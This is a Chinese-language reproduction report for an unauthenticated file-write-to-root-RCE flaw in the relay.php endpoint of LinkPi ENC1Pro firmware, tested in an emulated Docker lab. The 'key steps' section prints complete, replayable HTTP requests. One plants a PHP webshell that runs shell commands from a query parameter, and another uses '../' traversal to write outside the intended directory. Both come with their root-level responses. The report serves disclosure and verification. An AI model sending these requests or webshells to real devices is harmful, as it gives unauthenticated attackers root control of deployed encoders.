# VULN-relay-saveconfigfile-filewrite-rce —— LinkPi ENC1Pro 20260930 `relay.php` 未认证任意文件写入（`Conf::saveConfigFile` → 写 PHP webshell → root RCE，`../` 可出 `/link/`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1Pro（SigmaStar SS928V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`）
- 组件：`/link/webflex/link/ctx/conf.php` `Conf::saveConfigFile()`
- 根因：
  - `relay.php` 未鉴权派发；`saveConfigFile` 把 `file` 参数直接拼在 `/link/` 后作为 `file_put_contents` 目标，`data` 整段作为内容，无路径规范化、无扩展名限制。
  - php-fpm 以 root 运行，写入 `/link/webflex/<x>.php` 即可执行任意命令；`../` 可写到 `/link/` 之外（如 `/root/usb/`，经 `/usb/` alias 可访问）。
- 触发：未认证 `POST /link/relay.php conf/saveConfigFile`：`../webflex/fwprobe_<x>.php` + PHP 代码 → `GET /fwprobe_<x>.php?c=id`；另一路径 `../root/usb/fwprobe_trav_<x>.txt` → `GET /usb/fwprobe_trav_<x>.txt`。
- 可观察现象（实测）：
  - 对照：触发前两个文件均 404；`/dashboard.php` 302。
  - 写入 PHP 后 `GET /fwprobe_e2ddfece.php?c=id` 返回 `FWPROBE_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - 穿越路径 `../root/usb/...` 经 `/usb/` 读回成功（200）。
- 证据：`evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`（88 帧，sha256 `c347a329e3af5220eade3e9e0bff1210b6a29df0d6d96055a6fa415fde8c4070`）、`poc/VULN-relay-saveconfigfile-filewrite-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/link/webflex` 可写、php-fpm 以 root 运行、`/root/usb` 存在且 nginx `/usb/` alias 启用（默认镜像即满足）。
- 触发条件：访问 Web 端口 80；`/link/relay.php` 在 web root 下，nginx 直接可达。不依赖会话、不依赖上传接口。
- 与已交付条目的关系：入口是同一个未鉴权 relay 派发器（CVE-2026-155911）；本条是独立 sink（`file_put_contents`）与独立利用链，非参数重放。
- 同一派发器下还发现的注入 sink（与 CVE-2026-155911 同类的命令注入，见 `VULN-relay-ctx-cmdinj-multi`）：`conf/setFlipValue`、`conf/updateTimezoneConf`、`system/systemNetTest`、`system/formatDisk`、`system/tailscale` 等。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1pro-20260930.zip`（195,911,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS928/rootfs/rootfs-enc1pro-20260930.zip`；
  需经代理下载）
  - zip sha256：`33b6d74832d04ce3d735d5e3091bbe3c5f85319f986b63e83a628c827a484529`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4272 chunks，395,106,396 字节）sha256：`eeb89235b833a55ff47804793314dc647088fe0bccde450b8c6af0c216dca952`
  - 解包：`python3 tools/sparse_to_raw.py fw/unz/rootfs.ext4 work/rootfs.raw`（raw 1000 MiB，sha256 `0475c6dbe15e6e9a0191a712b090d5d80e57b847a18826251094d0f8b5d7efd2`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；`var/run/crond.reboot` 原 inode 模式 000，chmod 644 以便 docker build 读取）；
    包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致（差异仅厂商残留 `.nginx_dev.conf.swp`）。
    `/link/shell` 与其仅 `init/chip.sh` 不同（本机 `load_ss928v100`）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc1pro:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS928V100**（本批首个该芯片机型；同批 ENC2V2/ENC4 为 SS528V100、ENC4S/UVC2 为 SS524V100），
     **ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（php-fpm 二进制与 ENC2V2 逐字节一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS928V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     SS928 版 Monitor 启动时经 `libLinkIO` 的 `memmap()` 打开 `/dev/mem`，失败即 SIGSEGV（容器无该设备，
     见 §3「本轮改动」用稀疏普通文件代替）；`VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor
     （基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、GSV2011、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、gdb、
     gs12170、mqtt、rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC1Pro`，model=`ENC1Pro`，chip=`SS928V100`，`gpio.type`=sysfs、
     `gpio.name`=`gpio0_0`、`gpio.mux`=空串、`gpio.index`=`0`；`interfaceV` 为 HDMI。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1pro_20260930 linkpi-enc1pro:20260930
PORT=$(docker port linkpi_enc1pro_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-saveconfigfile-filewrite-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-saveconfigfile-filewrite-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /fwprobe_e2ddfece.php` | 404 |  |
| 29 | `GET /usb/fwprobe_trav_e2ddfece.txt` | 404 | 153 |
| 42 | `POST /link/relay.php` | 200 |  |
| 55 | `GET /fwprobe_e2ddfece.php?c=id` | 200 |  |
| 68 | `POST /link/relay.php` | 200 |  |
| 81 | `GET /usb/fwprobe_trav_e2ddfece.txt` | 200 | 44 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=65d5b9eff02b48e5ef8267d40616c81a; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /fwprobe_<hex>.php` → 404

```http
GET /fwprobe_e2ddfece.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `webflex/fwprobe_<hex>.php`（任意文件写）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 231
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "webflex/fwprobe_e2ddfece.php", "data": "<?php echo \"FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece|REMOTE=\" . $_SERVER[\"REMOTE_ADDR\"] . \"|\"; system($_GET[\"c\"] ?? \"id\"); ?>"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 4 步：读回：`GET /fwprobe_<hex>.php?c=id` → 200，`uid=0(root)`

```http
GET /fwprobe_e2ddfece.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：路径穿越：同一方法写 `../root/usb/fwprobe_trav_<hex>.txt`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 145
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "../root/usb/fwprobe_trav_e2ddfece.txt", "data": "FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 6 步：读回：`GET /usb/fwprobe_trav_<hex>.txt` → 200

```http
GET /usb/fwprobe_trav_e2ddfece.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b625798c9104176c6a5e01d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-saveconfigfile-filewrite-rce.pcap`：**88 帧**；sha256 `c347a329e3af5220eade3e9e0bff1210b6a29df0d6d96055a6fa415fde8c4070`
- nonce：`RV-b625798c9104176c6a5e01d9`（MANIFEST 同名；PCAP 原始字节出现 **11** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57909`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (auth gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /fwprobe_e2ddfece.php and /usb/fwprobe_trav_e2ddfece.txt are 404 before trigger: HTTP php=404 usb=404` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile accepted without session: HTTP 200 result='OK' body[:120]='{\n    "result": "OK"\n}'` |
| PASS | `readback: GET /fwprobe_e2ddfece.php?c=id runs as root and echoes run marker: HTTP 200 body='FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request reaches PHP from a non-loopback client: REMOTE_ADDR='192.168.65.1'` |
| PASS | `traversal: path ../root/usb/fwprobe_trav_e2ddfece.txt escapes /link/ and is served via /usb/: trigger HTTP 200 readback HTTP 200 body='FWPROBE_RV-b625798c9104176c6a5e01d9_e2ddfece'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 写入 `/link/` 之外其它目录（如 `/usr`、`/etc`）的可写性未逐条测。
- 真机重启后的持久化（webshell 在 webflex，落在 rootfs/overlay）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`
